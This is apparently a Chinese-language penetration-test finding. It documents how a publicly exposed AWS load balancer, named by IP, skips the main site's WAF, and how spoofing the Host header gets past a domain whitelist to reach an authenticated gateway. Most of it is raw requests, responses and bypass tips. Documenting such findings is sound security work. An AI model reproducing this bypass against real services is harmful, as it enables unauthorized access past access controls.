# 内部上游 ALB 公网直连 + /d 网关 Host 白名单绕过

## 前置
- 能直连 AWS ap-east-1 的 443（本例 18.166.244.16 / 16.163.237.148）
- python3 + 裸 ssl socket（自己控制 SNI 与 Host，避免任何代理改写）
- 第 3 步起需一枚普通会员 token + 与登录同一套设备头（X-Device-NO / X-Device-Fingerprint）

## 步骤

1) 确认 ALB 公网可达且不经过主站前置层
```
TLS SNI = alb-member-h5-...elb.amazonaws.com，Host 同名
GET /
→ 200，Server: nginx/1.30.2（不是主站的 IIS），body 3084B
→ body sha256 与主站 https://<主站>/ 首页逐字节相同
→ 两台 A 记录返回同一份 body ⇒ 同一套应用部署
```

2) 确认同一网关本体
```
GET /v1/
→ 200 application/json
{"ret":"OK","data":{"name":"oneinstall-api","status":"ok","dependencies":{"mysql":"ok","redis":"ok"}}}
```

3) 基线：域名白名单拦点成立
```
POST /d/frontend/member/member/info
Host: <ALB 域名>
Authorization: <token>
X-Device-NO / X-Device-Fingerprint: <与登录同套>
Content-Type: application/octet-stream
Content-Length: 0
→ 500，msgpack {"code":"C0034","msg":"Illegal domain: <ALB 域名>"}
```

4) 核心：同 IP、同 SNI、同 token，只把 Host 改成主站域名
```
Host: <主站域名>
→ 200，{"code":"C0009","msg":"HTTP消息转换失败: {0}"}
```
C0034 消失，请求进入 Java 网关业务层。
⇒ 白名单校验对象是客户端完全可控的 Host 头。

5) 排除「统一兜底」
- 同端点不带 Authorization → C0026「Your account is not logged in, please login first!」
- 同 token 回主站同端点 → 200 正常返回 memberId
⇒ 鉴权过滤器真实在跑，C0009 不是伪造响应。

6) 前缀面确认
`/d/{admin,manage,backend,console,ops,internal,pay,notify,callback}/...`、`/actuator/health`
→ 全部 405 / nginx，对照 `/d/frontend/member/member/info` → 200 C0026
⇒ 后台/回调命名空间未反代，别在此处反复投入。

## 判据
- 唯一变量对照：Host 从 ALB 域名改为主站域名，响应从 500/C0034 翻转为 200/业务码 ⇒ 绕过成立。
- 前置层绕过判据：ALB 侧 `Server: nginx`、无 `x-amzn-waf-action`、无 WAF 质询；主站同 URL `Server: IIS`。
- 若改回 ALB 域名仍能进业务层 ⇒ 本条不成立（说明还有别的放行条件）。

## 常见失败原因
- 用 curl 直连被代理改写 Host/SNI → C0034 恒现，假阴性；必须裸 socket 或 `--noproxy '*'` + `--resolve`。
- 只改 Host 不改 SNI（或反之）→ 证书/路由不对，落到别的 vhost。
- token 与登录设备头不配套 → C0000/C0026，被误判为「两套实例会话不共享」。
- 把 ALB 暴露本身当成账号接管：需另证登录端点与凭据面，未证前按「暴露面 + 前置层绕过」定级。